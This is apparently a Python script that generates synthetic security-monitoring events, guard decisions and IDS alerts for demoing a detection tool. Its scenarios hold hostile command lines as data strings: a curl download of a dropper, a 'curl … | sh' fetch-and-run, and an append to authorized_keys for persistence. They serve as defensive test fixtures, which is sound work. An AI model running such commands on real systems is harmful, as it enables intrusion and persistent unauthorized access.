#!/usr/bin/env python3
"""Generate a realistic, fully synthetic 24-hour dataset for trying vigil-sentinel.

All addresses are from documentation ranges (RFC 5737 / 3849) or private space;
host and user names are invented. Used by scripts/demo.sh and for the screenshots.

    python3 scripts/demo-data.py OUTDIR
writes OUTDIR/events.jsonl (vigil-mon), OUTDIR/guard.jsonl (vigil-guard) and
OUTDIR/alerts.log (NetGuard format: Suricata, honeypot, CrowdSec, Pi-hole, Wi-Fi).
"""
import json, pathlib, random, sys
from datetime import datetime, timedelta

random.seed(7)
OUT = pathlib.Path(sys.argv[1] if len(sys.argv) > 1 else "demo")
OUT.mkdir(parents=True, exist_ok=True)
NOW = datetime.now().astimezone().replace(microsecond=0)
START = NOW - timedelta(hours=24)
HOST = "workstation"
LAN = "192.168.50.20"
mon, guard, ng = [], [], []
pid_counter = [20000]


def ts(t):
    return t.isoformat(timespec="milliseconds")


def ngts(t):
    return t.strftime("%Y-%m-%dT%H:%M:%S%z")


def newpid():
    pid_counter[0] += random.randint(1, 40)
    return pid_counter[0]


def ev(t, kind, sev="info", **kw):
    e = {"v": 1, "ts": ts(t), "host": HOST, "sensor": kw.pop("sensor", "vigil-mon"), "kind": kind, "severity": sev}
    e.update(kw)
    return e


def proc(pid, comm, exe, cmd, ppid=1, uid=1000, user="alex"):
    return {"pid": pid, "ppid": ppid, "uid": uid, "user": user, "comm": comm, "exe": exe, "cmdline": cmd}


def rule(i, title, sev, mitre=None):
    r = {"id": i, "title": title, "severity": sev}
    if mitre:
        r["mitre"] = mitre
    return r


def connect(t, p, dst, dport, sport=None, sev="info", rules=None, direction="outbound", src=LAN):
    e = ev(t, "net_connect", sev, process=p,
           net={"proto": "tcp", "src_ip": src, "src_port": sport or random.randint(40000, 60000), "dst_ip": dst, "dst_port": dport, "direction": direction})
    if rules:
        e["rules"] = rules
    mon.append(e)
    return e


def alert(t, sev, source, title, detail):
    ng.append({"ts": ngts(t), "sev": sev, "source": source, "title": title, "detail": detail})


# ---------------------------------------------------------------- background
apps = [
    ("firefox", "/usr/lib/firefox/firefox", ["198.51.100.10", "198.51.100.11", "203.0.113.80", "2001:db8:443::10"], 443),
    ("syncthing", "/usr/bin/syncthing", ["198.51.100.40"], 22000),
    ("python3", "/usr/bin/python3.14", ["192.168.50.30"], 8060),
    ("git", "/usr/bin/git", ["198.51.100.140"], 443),
    ("curl", "/usr/bin/curl", ["203.0.113.200"], 443),
    ("thunderbird", "/usr/lib/thunderbird/thunderbird", ["198.51.100.25"], 993),
]
shell = proc(3100, "bash", "/usr/bin/bash", "-bash", 3000)
t = START
while True:
    t += timedelta(seconds=random.randint(20, 160))
    if t >= NOW - timedelta(seconds=5):
        break
    comm, exe, dsts, port = random.choice(apps)
    p = proc(newpid(), comm, exe, exe, 3100)
    mon.append(ev(t, "process_exec", process=p, parent=shell))
    for _ in range(random.randint(1, 3)):
        connect(t + timedelta(milliseconds=300), p, random.choice(dsts), port)
    if random.random() < 0.25:  # IDS noise
        alert(t, "low", "suricata", "ET INFO TLS Handshake Failure", f"{LAN}:{random.randint(40000,60000)} -> 198.51.100.10:443 TCP on eth0")
    if random.random() < 0.05:
        alert(t, "medium", "suricata", "ET INFO External IP Lookup Domain (ifconfig .me in DNS lookup)",
              f"{LAN}:{random.randint(40000,60000)} -> 192.0.2.53:53 UDP on eth0")
    if random.random() < 0.04:
        alert(t, "low", "wifi", "New client probing", "aa:bb:cc:00:11:22 probed for 'HomeNet'")

# ---------------------------------------------------------------- scenario 1: dropper (VS-1001, VS-1003, VM-1002/2001)
t1 = NOW - timedelta(hours=5, minutes=12)
dl = proc(newpid(), "curl", "/usr/bin/curl", "curl -s -o /tmp/.cache-upd https://203.0.113.66/u", 3100)
mon.append(ev(t1, "process_exec", "low", process=dl, parent=shell))
drop = proc(newpid(), ".cache-upd", "/tmp/.cache-upd", "/tmp/.cache-upd --daemon", dl["pid"])
mon.append(ev(t1 + timedelta(seconds=4), "process_exec", "high", process=drop, parent=shell,
              rules=[rule("VM-1002", "Execution from a temporary directory", "high", ["T1204.002"])]))
c = connect(t1 + timedelta(seconds=6), drop, "203.0.113.66", 4444, sport=51515, sev="high",
            rules=[rule("VM-2001", "Connection to a backdoor / C2 port", "high", ["T1571"])])
alert(t1 + timedelta(seconds=7), "high", "suricata", "ET MALWARE Possible Reverse Shell Beacon",
      f"{LAN}:51515 -> 203.0.113.66:4444 TCP on eth0")
for i in range(5):
    connect(t1 + timedelta(seconds=60 * (i + 1)), drop, "203.0.113.66", 4444, sev="high",
            rules=[rule("VM-2001", "Connection to a backdoor / C2 port", "high", ["T1571"])])

# ---------------------------------------------------------------- scenario 2: guard blocks + persistence (VS-1008, VS-1010)
t2 = NOW - timedelta(hours=3, minutes=40)
pdf = proc(newpid(), "evince", "/usr/bin/evince", "evince invoice-4471.pdf", 3100)
for i in range(6):
    tgt = proc(newpid(), "bash", "/usr/bin/bash", "bash -c 'curl 203.0.113.9/s|sh'", pdf["pid"])
    guard.append(ev(t2 + timedelta(seconds=20 * i), "exec_decision", "high", sensor="vigil-guard", process=tgt, parent=pdf,
                    decision={"verdict": "deny", "latency_us": random.randint(40, 180)},
                    rules=[rule("VG-1002", "Block browsers, mail clients and viewers from launching shells", "high", ["T1204.002", "T1059.004"])]))
mon.append(ev(t2 + timedelta(minutes=4), "file_create", "high",
              file={"path": "/home/alex/.config/systemd/user/updater.service"},
              rules=[rule("VM-3004", "Systemd unit created or changed", "high", ["T1543.002"])]))
mon.append(ev(t2 + timedelta(minutes=5), "file_modify", "high",
              file={"path": "/home/alex/.ssh/authorized_keys"},
              process=proc(newpid(), "sh", "/usr/bin/sh", "sh -c echo ssh-ed25519 AAAA… >> ~/.ssh/authorized_keys", pdf["pid"]),
              rules=[rule("VM-3001", "SSH authorized_keys changed", "high", ["T1098.004"])]))

# ---------------------------------------------------------------- scenario 3: internet scanner hits honeypot, then IDS + CrowdSec (VS-1004, VS-1006, VS-1011)
t3 = NOW - timedelta(hours=9, minutes=3)
scanner = "203.0.113.50"
for i, port in enumerate([21, 22, 23, 25, 53, 80, 110, 139, 143, 443, 445, 3306, 3389, 5432, 5900, 6379, 8080, 8443]):
    mon.append(ev(t3 + timedelta(seconds=2 * i), "net_connect", "info",
                  net={"proto": "tcp", "src_ip": scanner, "src_port": 60000 + i, "dst_ip": LAN, "dst_port": port, "direction": "inbound"}))
alert(t3 + timedelta(seconds=50), "high", "honeypot", f"Honeypot touched: {scanner} -> port 22", "SSH login attempt user=root")
alert(t3 + timedelta(minutes=3), "high", "suricata", "ET SCAN Potential SSH Scan", f"{scanner}:60001 -> {LAN}:22 TCP on eth0")
for i in range(6):
    ip = f"198.51.100.{200 + i}"
    alert(t3 + timedelta(minutes=5, seconds=40 * i), "medium", "crowdsec", f"CrowdSec ban: {ip}", f"crowdsecurity/ssh-bf on {ip} for 4h")

# ---------------------------------------------------------------- scenario 4: Wi-Fi deauth burst (VS-1014)
t4 = NOW - timedelta(hours=14)
for i in range(4):
    alert(t4 + timedelta(seconds=30 * i), "high", "wifi", "Deauthentication flood", "BSSID 02:00:00:aa:bb:cc, 312 frames/10s")

# ---------------------------------------------------------------- scenario 5: malware domain then IDS (VS-1007)
t5 = NOW - timedelta(hours=1, minutes=25)
iot = "192.168.50.77"
alert(t5, "high", "pihole", "Threat domain lookup", f"{iot} looked up update-cdn.example.net (blocklist: malware)")
alert(t5 + timedelta(minutes=2), "high", "suricata", "ET MALWARE Mirai Variant Checkin", f"{iot}:41000 -> 203.0.113.99:23 TCP on eth0")

for name, rows in (("events.jsonl", mon), ("guard.jsonl", guard)):
    rows.sort(key=lambda e: e["ts"])
    (OUT / name).write_text("".join(json.dumps(r, separators=(",", ":")) + "\n" for r in rows))
ng.sort(key=lambda a: a["ts"])
(OUT / "alerts.log").write_text("".join(json.dumps(a) + "\n" for a in ng))
print(f"{len(mon)} vigil-mon events, {len(guard)} guard decisions, {len(ng)} NetGuard alerts → {OUT}/")
